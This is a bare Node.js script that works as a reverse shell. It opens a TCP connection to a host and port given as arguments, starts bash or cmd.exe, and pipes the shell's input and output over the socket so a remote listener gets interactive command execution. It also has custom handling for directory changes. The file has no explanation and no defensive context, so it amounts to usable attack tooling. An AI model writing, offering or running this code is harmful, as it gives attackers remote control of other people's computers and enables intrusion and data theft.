const net = require('net');
const { spawn } = require('child_process');

const args = process.argv.slice(2);
const host = args[0] || '127.0.0.1';
const port = parseInt(args[1]) || 80;

const client = new net.Socket();

client.connect(port, host, () => {

  const shell = process.platform === 'win32' ? 'cmd.exe' : 'bash';
  const proc = spawn(shell, [], { stdio: ['pipe', 'pipe', 'pipe'] });

  proc.stdout.pipe(client);
  proc.stderr.pipe(client);
  client.pipe(proc.stdin);

  let currentDir = process.cwd();
  client.on('data', (data) => {
    const command = data.toString().trim();
    if (command.startsWith('cd ') || command === 'cd') {
      const newDir = command.substring(3).trim();
      try {
        process.chdir(newDir || '/');
        currentDir = process.cwd();
        client.write(`\nDirectory changed to: ${currentDir}\n${shell}> `);
      } catch (err) {
        client.write(`\nError: ${err.message}\n${shell}> `);
      }
      return;
    }
  });

  client.on('end', () => {
    proc.kill();
  });

  proc.on('close', (code) => {
    client.end();
  });
});

client.on('error', (err) => {
  console.error('Connection error:', err.message);
});
